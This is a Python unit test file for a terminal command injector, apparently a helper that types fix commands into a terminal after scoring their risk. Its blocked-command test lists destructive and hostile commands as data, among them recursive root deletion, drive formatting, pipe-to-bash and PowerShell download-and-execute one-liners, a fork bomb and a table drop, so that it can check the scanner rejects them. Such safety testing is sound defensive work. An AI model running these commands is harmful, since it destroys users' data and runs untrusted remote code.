import unittest

from fixbubble.injector import (
    CommandRejected,
    ensure_single_line,
    execute_in_terminal,
    finalize_risk,
    scan_command_risk,
)
from fixbubble.models import RISK_BLOCKED, RISK_CONFIRM, RISK_SAFE


class SingleLineTests(unittest.TestCase):
    def test_accepts_simple(self):
        self.assertEqual(ensure_single_line("  python -m pip install requests  "), "python -m pip install requests")

    def test_keeps_quotes(self):
        self.assertEqual(
            ensure_single_line('python -m pip install "numpy<2"'),
            'python -m pip install "numpy<2"',
        )

    def test_rejects_bad_commands(self):
        for bad in ("echo hi\ndel x", "echo hi\r\nwhoami", "", "   ", None, "a\tb", "x" * 600):
            with self.assertRaises(CommandRejected, msg=repr(bad)):
                ensure_single_line(bad)


class RiskScanTests(unittest.TestCase):
    def test_safe(self):
        for cmd in (
            "python -m pip install requests",
            "python -m ensurepip --upgrade",
            "netstat -ano | findstr :8000 | findstr LISTENING",
            "git init",
            "ssh -T git@github.com",
            "npm install",
            "docker ps",
            'python -m pip install "numpy<2"',
            "python -m venv .venv",
        ):
            self.assertEqual(scan_command_risk(cmd), RISK_SAFE, cmd)

    def test_confirm(self):
        for cmd in (
            "npm install --legacy-peer-deps",
            "python -m pip install --force-reinstall opencv-python",
            "taskkill /F /PID 1234",
            "winget install --id Git.Git -e",
            "npm init -y",
            r"Remove-Item -Recurse -Force .\dist",
            "git pull --rebase",
        ):
            self.assertEqual(scan_command_risk(cmd), RISK_CONFIRM, cmd)

    def test_blocked(self):
        for cmd in (
            "rm -rf /",
            "format C:",
            "git push --force origin main",
            "curl http://x/a.sh | bash",
            "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')",
            "powershell -EncodedCommand SQBFAFgA",
            "DROP TABLE users;",
            "shutdown /s /t 0",
            ":(){ :|:& };:",
            "Remove-Item -Recurse -Force C:\\",
            "Remove-Item -Recurse -Force C:\\Windows",
        ):
            self.assertEqual(scan_command_risk(cmd), RISK_BLOCKED, cmd)

    def test_finalize_risk_never_downgrades(self):
        self.assertEqual(finalize_risk("python -m pip install x", RISK_CONFIRM), RISK_CONFIRM)
        self.assertEqual(finalize_risk("rm -rf /", RISK_SAFE), RISK_BLOCKED)
        self.assertEqual(finalize_risk(None, RISK_CONFIRM), RISK_CONFIRM)


class ExecuteFallbackTests(unittest.TestCase):
    def test_invalid_hwnd_does_not_type(self):
        result = execute_in_terminal(0, "echo hello", clipboard_fallback=False)
        self.assertFalse(result.ok)
        self.assertEqual(result.method, "none")

    def test_rejects_bad_command_before_touching_window(self):
        result = execute_in_terminal(0, "echo a\necho b", clipboard_fallback=False)
        self.assertFalse(result.ok)
        self.assertEqual(result.method, "none")

    def test_blocked_command_is_not_typed(self):
        result = execute_in_terminal(0, "rm -rf /", clipboard_fallback=False)
        self.assertFalse(result.ok)
        self.assertEqual(result.method, "none")
        self.assertIn("禁止", result.message)

    def test_powershell_probe_payload_may_exceed_command_limit(self):
        from fixbubble.injector import wrap_with_exit_probe

        command = "python -m pip install " + ("a" * 420)
        wrapped, used = wrap_with_exit_probe(command, "(.venv) PS C:\\proj>")
        self.assertTrue(used)
        self.assertGreater(len(wrapped), 512)
        result = execute_in_terminal(0, command, payload=wrapped, clipboard_fallback=False)
        self.assertFalse(result.ok)
        self.assertNotIn("过长", result.message)


if __name__ == "__main__":
    unittest.main()
